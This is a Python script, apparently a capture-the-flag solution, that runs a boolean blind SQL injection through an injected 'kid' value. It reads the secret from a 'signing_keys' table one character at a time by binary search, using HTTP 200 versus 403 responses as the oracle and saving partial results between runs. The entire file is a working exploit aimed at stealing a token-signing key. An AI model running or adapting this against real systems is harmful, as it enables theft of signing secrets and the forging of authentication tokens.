import sys,time,os
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
import sqli_blind as S
PARTIAL='/home/thinh/ctf/bypassctf/scratch/72/signing_key_partial.txt'
def log(*a):
    print(*a, flush=True)
def oracle(cond):
    for attempt in range(4):
        kid = f"' UNION SELECT CASE WHEN ({cond}) THEN 'mykey42' ELSE 'zzz' END -- "
        st,b = S.raw_probe(kid)
        if st in (200,403):
            time.sleep(0.30)
            return st==200
        time.sleep(3)
    raise SystemExit(f"oracle failed: {st} {b}")
EXPR="SELECT secret FROM signing_keys LIMIT 1"
# verify pure hex
hexish = not oracle(f"EXISTS(SELECT 1 FROM signing_keys WHERE secret GLOB '*[^0-9a-f]*')")
log("hex only?", hexish)
lo_c, hi_c = (48,102) if hexish else (32,126)
prefix = open(PARTIAL).read().strip() if os.path.exists(PARTIAL) else ""
log("starting prefix:", repr(prefix))
# length
L=48
for i in range(len(prefix)+1, L+1):
    a,b=lo_c,hi_c
    while a<b:
        mid=(a+b)//2
        if oracle(f"unicode(substr(({EXPR}),{i},1))>{mid}"): a=mid+1
        else: b=mid
    prefix += chr(a)
    open(PARTIAL,'w').write(prefix)
    log(f"{i}/{L}: {prefix}")
open(PARTIAL+'.done','w').write(prefix)
log("DONE", prefix)
